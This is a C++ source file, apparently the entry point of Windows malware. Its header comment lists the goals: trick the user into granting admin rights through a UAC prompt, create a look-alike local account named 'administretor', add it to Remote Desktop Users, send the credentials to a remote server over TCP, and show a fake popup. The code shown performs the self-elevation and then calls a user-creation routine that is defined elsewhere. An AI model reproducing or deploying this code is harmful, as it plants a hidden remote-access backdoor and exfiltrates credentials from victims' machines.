/*

Assumption:

1. Victim is using Windows 11 pro and Remote Desktop enabled.
        

objectives:

1. propagate popup window that asks user for admin privilege
2. create local user named administretor
3. add local user to remote desktop users
4. send username and password to remote server using tcp socket
5. propagate fake popup message


pre-requisites:
1. create c++ project in visual studio
2. add letsgo.cpp, apis.h, apis.cpp into project directory
3. goto Project-><project name> properties->Linker->Input->Additional Dependencies
4. add ws2_32.lib
5. add Netapi32.lib

*/

#include "apis.h"

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    if (!is_admin()) {

        wchar_t buffer[MAX_PATH];
        DWORD result = GetModuleFileNameW(NULL, buffer, MAX_PATH); // get absolute path of currently running process
        if (result <= 0) {
            exit(1);
        }

        SHELLEXECUTEINFO sei = {sizeof(sei)};
	    sei.cbSize = sizeof(sei);
        sei.lpVerb = L"runas";
        sei.fMask = SEE_MASK_NOCLOSEPROCESS;
        sei.lpFile = buffer;
        sei.hwnd = NULL;
        sei.nShow = SW_NORMAL;
	    sei.lpDirectory = NULL;
	    sei.lpParameters = NULL;

        if (!ShellExecuteEx(&sei)) {
            return 1;
        }

        WaitForSingleObject(sei.hProcess, INFINITE);
        CloseHandle(sei.hProcess);
        return 0;
    }

    if(AllocConsole()) { // for debigging
        FILE* fOut = NULL;
        freopen_s(&fOut, "CONOUT$", "w", stdout);
    }
    user_init();
    

    

    return 0;
}
